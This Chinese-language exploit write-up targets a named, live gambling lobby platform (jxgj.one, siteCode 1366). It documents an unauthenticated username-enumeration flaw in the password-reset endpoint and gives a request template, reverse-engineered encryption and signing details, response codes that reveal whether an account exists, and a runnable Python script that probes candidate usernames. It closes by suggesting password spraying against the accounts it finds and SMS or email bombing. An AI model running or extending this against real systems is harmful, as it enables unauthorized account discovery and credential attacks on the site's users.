## 原理
白标博彩 SaaS 大厅（jxyl2.vip 前端 → www.jxgj.one /hall 网关，siteCode=1366）的找回密码流程：
  1) getAccountVerifyList  —— 前置极验（无论用户名是否存在都回 code=1119 + 恒定 msg 的 md5 串）
  2) resetPassVerify       —— 真正校验用户名「是否存在 + 绑定的安全验证方式是否匹配」
第 2 步没有挂极验、也不需要登录态/Cookie，异常分支直接泄露账号状态，形成差分 oracle。

## 前置条件
- 目标 /hall 网关公网可达（多域名镜像：www.jxgj.one / www.jxyl.cam / www.jxyl6.cyou ... 同栈同 siteCode）
- 一个静态游客 token（前端 chunk 硬编码，游客身份即可，不代表任何个人账号）
- 能复现 json_cipher 信封：
    K(token) = md5(token + md5(token))[2:18]
    IV       = "5421698523412578"
    body     = AES-128-CBC + ZeroPadding(补\x00) + base64 后的 JSON，外层 {"encryptString": "<b64>"}
    签名 SK  = 前端 crypto 单例 getSK()，sign = AES-CBC(SK, serverTime + x-request-id)
（密钥/token 具体值请按知识库条目 jxyl2-vip-lobby-runtime-crypto-sitecode1366 现场取；硬编码值会随前端发布变化。）

## 请求模板
POST /hall/api/member/user/notLogin/resetPassVerify HTTP/1.1
Host: www.jxgj.one
content-type: application/json
x-data-mode: json_cipher
token: <静态游客 token>
sitecode: 1366
currency: USDT
language: zh
platformType: 5
x-request-id: <uuid>
sign: <AES-CBC(SK, serverTime + x-request-id) 的 base64>
timestamp: <ms 或 s，与 sign 内 serverTime 一致>

{"encryptString":"<AES-CBC(K, {\"username\":\"<候选>\",\"firstVerify\":{\"type\":3,\"phone\":\"8613800000000\",\"phone_code\":\"000000\"}})>"}

说明：firstVerify 用 type=3（手机）+ 任意号码 + 任意 6 位码即可，不必真的有验证码；差异出在 username 的查库结果。

## 判定
| username 状态 | code | errorCode | msg |
|---|---|---|---|
| 存在且已配置安全验证（admin 实测） | 1247 | 41031247 | 安全配置有更新，请再次操作 |
| 不存在 / 未配置（负控基线） | 1251 | 41031251 | 账号或者手机验证码错误 |
| 命中极验前置（该步不泄露存在性） | 1119 | 41031119 | a85589d7cec863339cff239c6e747280 |

稳定复现：admin 连打两次都 1247，间隔 5 分钟重放同包仍 1247。

## 复现脚本
```python
#!/usr/bin/env python3
# jxgj resetPassVerify 未认证账号枚举
# deps: pip install requests pycryptodome
import sys, json, uuid, time, base64, hashlib
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE   = "https://www.jxgj.one"
TOKEN  = "<静态游客 token，按 1324 现场取>"      # 例: 前端硬编码的游客 token
SK     = "<前端 getSK()>"                        # 仅用于 sign
SITE   = "1366"

IV = b"5421698523412578"

def zero_pad(b, bs=16):
    return b + b"\x00" * ((bs - len(b) % bs) % bs)

def aes_b64(key: bytes, plain: bytes) -> str:
    c = AES.new(key, AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(zero_pad(plain))).decode()

def key_of(tok: str) -> bytes:
    h = hashlib.md5(tok.encode()).hexdigest()
    return hashlib.md5((tok + h).encode()).hexdigest()[2:18].encode()

def call(username, base=BASE, token=TOKEN, site=SITE, timeout=12):
    rid = str(uuid.uuid4())
    ts  = str(int(time.time() * 1000))
    payload = {"username": username,
               "firstVerify": {"type": 3, "phone": "8613800000000", "phone_code": "000000"}}
    body = json.dumps({"encryptString": aes_b64(key_of(token),
                                               json.dumps(payload).encode())})
    headers = {
        "content-type": "application/json",
        "x-data-mode": "json_cipher",
        "token": token,
        "sitecode": site,
        "currency": "USDT",
        "language": "zh",
        "platformType": "5",
        "x-request-id": rid,
        "timestamp": ts,
        "sign": aes_b64(SK.encode(), (ts + rid).encode()),
    }
    r = requests.post(base + "/hall/api/member/user/notLogin/resetPassVerify",
                      data=body, headers=headers, timeout=timeout, verify=False)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"raw": r.text[:300]}

if __name__ == "__main__":
    cands = sys.argv[1:] or ["admin", "root", "test"]
    for u in cands:
        code, j = call(u)
        bcode = j.get("code")
        verdict = {1247: "EXISTS(已配置安全验证)", 1251: "NOT-EXISTS", 1119: "GATE(极验前置,不可判)"}.get(bcode, "?")
        print(f"{u:24s} http={code} code={bcode} {verdict}  {j.get('msg')}")
        time.sleep(1.5)
```

## 失败常见原因
- 返回 402/4100402「操作失败，请联系客服」→ 设备校验，直接打该接口被拦；本接口一般不受影响，但换域名后要复测。
- 返回解析失败 / 空体 → x-data-mode 不对。同栈 bffApi 用 `chipher`，本接口用 `json_cipher`，两者信封参数相同但模式头不同，先按 1324 确认。
- 返回「签名错误」类 → sign 的拼接是 `serverTime + x-request-id`（有的版本用 `serverTime + timestamp`），AES ZeroPadding+base64，SK 取前端单例。
- 所有候选都 1251 → token 过期/租户错：重新取游客 token，并核对 siteCode 与前端站点匹配。
- 所有候选都 1247 → 大概率信封/字段名错解成了另一个分支（如 firstVerify 被忽略），用已知存在的 admin 做正控自检。
- 被极验统一拦成 1119 → 你打的是 getAccountVerifyList 或流程更前面的步骤；本漏洞只在 resetPassVerify 暴露差分。

## 局限与延伸
- 1247 语义可能是「已存在，但你提交的 type=3 与其已绑定的验证方式不符」，因此可稳定区分的是「该标识与其他候选不同」。要证明对所有真实账号通用，需拿另一个已确认真实存在的账号（如同栈其它接口泄露的运营账号）交叉复测。
- 拿到有效用户名后，接口令强度验证（弱口令/喷洒），或对 1247 的账号改 type 枚举其绑定方式（type=1 邮箱 / type=2 其他 / type=4 ...），进一步做短信/邮件轰炸面评估。